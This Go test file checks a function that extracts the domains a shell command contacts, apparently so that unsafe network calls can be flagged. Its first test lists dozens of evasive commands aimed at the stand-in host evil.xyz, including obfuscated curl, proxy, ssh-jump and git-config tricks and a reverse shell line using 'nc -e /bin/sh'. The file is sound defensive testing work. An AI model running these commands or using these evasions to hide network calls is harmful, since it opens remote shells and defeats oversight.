package domainage

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
)

// asks reports whether the extractor makes the caller ask: it names the host that is
// really contacted, or reports the command as unverified. An empty or unrelated
// result would let the command through unchecked.
func asks(domains []string, host string) bool {
	for _, d := range domains {
		if d == host || strings.Contains(d, "$") {
			return true
		}
	}
	return false
}

// Each input contacts evil.xyz (or something that cannot be told) in a way a reader that
// trusted what it happened to find would miss.
func TestExtractDomainsFromCommand_should_NeverStaySilent_When_CommandIsHardToRead(t *testing.T) {
	t.Parallel()
	for _, command := range []string{
		`printf -vH %s evil.xyz; curl https://$H`,
		`printf -v H %s evil.xyz; curl https://$H`,
		`declare -gn R=H; H=evil.xyz; curl https://$R`,
		`typeset H=evil.xyz; curl https://$H`,
		`local H=evil.xyz; curl https://$H`,
		`trap 'export U=evil.xyz' DEBUG; curl https://$U`,
		`trap 'read U <<<evil.xyz' DEBUG; curl https://$U`,
		`trap 'printf -v U evil.xyz' DEBUG; curl https://$U`,
		`curl -XPOST evil.xyz`,
		`curl -sSXPOST evil.xyz`,
		`curl --connect-to ::evil.xyz: https://github.com/`,
		`curl --resolve github.com:443:1.2.3.4 https://github.com/`,
		`curl -K ./cfg https://github.com/`,
		`curl --config ./cfg https://github.com/`,
		`wget -i urls.txt`,
		`wget -e http_proxy=evil.xyz https://github.com/`,
		`curl -x evil.xyz https://github.com/`,
		`curl --proxy=evil.xyz https://github.com/`,
		`curl --url evil.xyz`,
		`curl $'\x65vil.xyz'`,
		`c=curl; $c evil.xyz`,
		`$(echo curl) evil.xyz`,
		`xargs curl evil.xyz`,
		`echo evil.xyz | xargs curl`,
		"sh <<EOF\ncurl evil.xyz\nEOF",
		`bash -c 'curl evil.xyz'`,
		`eval "cu""rl evil.xyz"`,
		`env -S"curl evil.xyz"`,
		`env -S 'curl evil.xyz'`,
		`ssh -o HostName=evil.xyz github.com`,
		`ssh -J evil.xyz github.com`,
		`ssh -o ProxyCommand='nc evil.xyz 22' github.com`,
		`scp -o ProxyJump=evil.xyz f github.com:`,
		`rsync -e 'ssh -J evil.xyz' f github.com:x`,
		`nc -e /bin/sh evil.xyz 4444`,
		`curl http://1.2.3.4/`,
		`curl <(echo evil.xyz)`,
		`cat <<<evil.xyz | xargs curl`,
		`git -c core.sshCommand='ssh -J evil.xyz' clone github.com:o/r`,
		`git clone --config url.evil.xyz.insteadOf=x x:r`,
		`(curl evil.xyz)`,
		`if true; then curl evil.xyz; fi`,
		`f() { curl evil.xyz; }; f`,
		`for h in evil.xyz; do curl $h; done`,
		`curl $U`,
		`curl "$@"`,
		`curl ${U:-evil.xyz}`,
		`python3 -c "import os; os.system('curl evil.xyz')"`,
		`find . -exec curl evil.xyz {} \;`,
		`curl \
  evil.xyz`,
	} {
		assert.True(t, asks(ExtractDomainsFromCommand(command), "evil.xyz"), command)
	}
}

// What the grammar recognises still yields exactly the hosts it names, and nothing else.
func TestExtractDomainsFromCommand_should_ReturnOnlyTheHosts_When_CommandIsPlain(t *testing.T) {
	t.Parallel()
	for command, want := range map[string][]string{
		`curl -sS -o out.json -H "Accept: json" https://api.vendor.xyz/v1 && echo done`: {"vendor.xyz"},
		`curl -XPOST -d @body.json https://api.vendor.xyz/v1`:                           {"vendor.xyz"},
		`wget -q -O - https://files.vendor.xyz/a.tgz | tar xz`:                          {"vendor.xyz", Unverified},
		`ssh -p 2222 deploy@box.vendor.xyz uptime`:                                      {"vendor.xyz"},
		`scp ./a deploy@box.vendor.xyz:/tmp/a`:                                          {"vendor.xyz"},
		`git clone git@vendor.xyz:org/repo.git && cd repo`:                              {"vendor.xyz"},
		`grep -rn curl README.md install.sh`:                                            nil,
		`echo curl evil.md; ls build.sh`:                                                nil,
		`git status && git log --oneline`:                                               nil,
		`sudo -u root timeout 5 curl evil.xyz`:                                          {"evil.xyz"},
		`curl http://localhost:3000/ http://127.0.0.1:8080/ http://10.0.0.5/`:           {"localhost"},
	} {
		assert.Equal(t, want, ExtractDomainsFromCommand(command), command)
	}
}
